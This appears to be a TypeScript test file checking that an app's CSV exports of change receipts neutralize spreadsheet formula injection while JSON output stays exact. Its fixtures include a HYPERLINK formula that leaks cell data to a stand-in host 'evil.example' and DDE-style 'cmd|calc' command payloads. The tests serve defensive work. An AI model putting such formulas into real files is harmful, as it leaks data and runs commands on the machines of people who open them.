import assert from 'node:assert/strict';
import { describe, it } from 'node:test';
import { createActions } from '../src/app.js';
import { csvEscape, exportReceiptsCsv, neutralizeCsvFormula } from '../src/core/export.js';
import { verifyChain } from '../src/core/integrity.js';
import { memoryStore } from '../src/core/storage.js';

/** Minimal RFC 4180 parser so tests read cells the way a spreadsheet would. */
function parseCsv(text: string): string[][] {
  const rows: string[][] = [];
  let row: string[] = [];
  let cell = '';
  let quoted = false;
  for (let i = 0; i < text.length; i += 1) {
    const ch = text[i];
    if (quoted) {
      if (ch === '"' && text[i + 1] === '"') {
        cell += '"';
        i += 1;
      } else if (ch === '"') {
        quoted = false;
      } else {
        cell += ch;
      }
    } else if (ch === '"') {
      quoted = true;
    } else if (ch === ',') {
      row.push(cell);
      cell = '';
    } else if (ch === '\n') {
      row.push(cell);
      rows.push(row);
      row = [];
      cell = '';
    } else {
      cell += ch;
    }
  }
  if (cell !== '' || row.length > 0) {
    row.push(cell);
    rows.push(row);
  }
  return rows;
}

function setup() {
  const store = memoryStore();
  const app = createActions({
    store,
    postComment: async () => ({ ok: true }),
    hasGlobalPermission: async () => true,
    hasProjectPermission: async () => true,
    now: () => 1_000_000,
  });
  return { app, store };
}

const FORMULA_STARTS = ['=', '+', '-', '@', '\t', '\r', '\uFF1D', '\uFF0B', '\uFF0D', '\uFF20'];

describe('neutralizeCsvFormula', () => {
  it('prefixes an apostrophe to every formula trigger', () => {
    for (const start of FORMULA_STARTS) {
      const value = `${start}HYPERLINK("https://evil.example","open")`;
      assert.equal(neutralizeCsvFormula(value), `'${value}`, JSON.stringify(start));
    }
  });

  it('leaves plain text, empty cells, and plain numbers alone', () => {
    for (const value of ['', 'Rotate the token', 'a=b', ' x', '0.8', '-0.5', '+3', '1e-3', '-.5', '42']) {
      assert.equal(neutralizeCsvFormula(value), value);
    }
  });

  it('still neutralizes values that only look numeric at the start', () => {
    assert.equal(neutralizeCsvFormula('-1+cmd|calc'), "'-1+cmd|calc");
    assert.equal(neutralizeCsvFormula('+1-2'), "'+1-2");
  });

  it('neutralizes before quoting, so the quote wraps the apostrophe', () => {
    assert.equal(csvEscape('=1,2'), `"'=1,2"`);
    assert.equal(csvEscape('@SUM(A1:A2)'), "'@SUM(A1:A2)");
    assert.equal(csvEscape(undefined), '');
  });
});

describe('CSV export against formula injection', () => {
  it('neutralizes a malicious summary and reasons in record-change -> export-receipts csv', async () => {
    const { app } = setup();
    const summary = '=HYPERLINK("https://evil.example/?leak="&A1,"Click to approve")';
    const recorded = await app.recordChange({
      issueKey: 'ENG-7',
      summary,
      riskLevel: 'low',
      confidence: 0.9,
      reasons: '@SUM(1+1)*cmd|" /C calc"!A0',
    });
    assert.equal(recorded.ok, true);
    const exported = await app.exportReceipts({ issueKey: 'ENG-7', format: 'csv' });
    assert.equal(exported.ok, true);
    const rows = parseCsv(String(exported.content));
    const header = rows[0];
    const row = rows[1];
    const cell = (name: string) => row[header.indexOf(name)];
    assert.equal(cell('summary'), `'${summary}`);
    assert.ok(cell('reasons').startsWith("'@SUM"));
    for (const value of row) {
      assert.ok(!/^[=+\-@\t\r]/.test(value), `cell would run as a formula: ${value}`);
    }
    assert.equal(cell('confidence'), '0.9');
    assert.equal(cell('riskLevel'), 'low');
  });

  it('keeps the exact input in storage, the hash chain, and the JSON export', async () => {
    const { app } = setup();
    const summary = '-2+3 then =cmd';
    await app.recordChange({ issueKey: 'ENG-8', summary, riskLevel: 'low', confidence: 0.5, reasons: 'test' });
    const json = await app.exportReceipts({ issueKey: 'ENG-8', format: 'json' });
    const parsed = JSON.parse(String(json.content));
    assert.equal(parsed[0].input.summary, summary);
    assert.equal(verifyChain([...parsed].reverse()).ok, true);
    const csv = exportReceiptsCsv(parsed);
    assert.match(csv, /'-2\+3 then =cmd/);
  });

  it('neutralizes the project-level CSV export too', async () => {
    const { app } = setup();
    await app.recordChange({ issueKey: 'ENG-9', summary: '+cmd', riskLevel: 'low', confidence: 0.5, reasons: 'x' });
    const exported = await app.exportProjectReceipts({ projectKey: 'ENG', format: 'csv' });
    assert.equal(exported.ok, true);
    const rows = parseCsv(String(exported.content));
    assert.equal(rows[1][rows[0].indexOf('summary')], "'+cmd");
  });

  it('neutralizes a malicious formula in review.note across issue and project CSV exports while keeping JSON exact', async () => {
    const { app } = setup();
    const recorded = await app.recordChange({
      issueKey: 'ENG-10',
      summary: 'Rotate webhook key',
      riskLevel: 'high',
      confidence: 0.9,
      reasons: ['scheduled rotation'],
    });
    assert.equal(recorded.ok, true);
    const receiptId = (recorded.receipt as { receiptId: string }).receiptId;
    const maliciousNote = '=HYPERLINK("https://evil.example","approve")';
    const decided = await app.decideFromPayload({
      issueKey: 'ENG-10',
      receiptId,
      decision: 'approved',
      note: maliciousNote,
      context: { accountId: 'reviewer-1' },
    });
    assert.equal(decided.ok, true);

    const issueCsv = await app.exportReceipts({ issueKey: 'ENG-10', format: 'csv' });
    assert.equal(issueCsv.ok, true);
    const issueRows = parseCsv(String(issueCsv.content));
    assert.equal(issueRows[1][issueRows[0].indexOf('reviewNote')], `'${maliciousNote}`);

    const projectCsv = await app.exportProjectReceipts({ projectKey: 'ENG', format: 'csv' });
    assert.equal(projectCsv.ok, true);
    const projRows = parseCsv(String(projectCsv.content));
    assert.equal(projRows[1][projRows[0].indexOf('reviewNote')], `'${maliciousNote}`);

    const issueJson = await app.exportReceipts({ issueKey: 'ENG-10', format: 'json' });
    const parsed = JSON.parse(String(issueJson.content));
    assert.equal(parsed[0].review.note, maliciousNote);
    assert.equal(verifyChain([...parsed].reverse()).ok, true);
  });
});
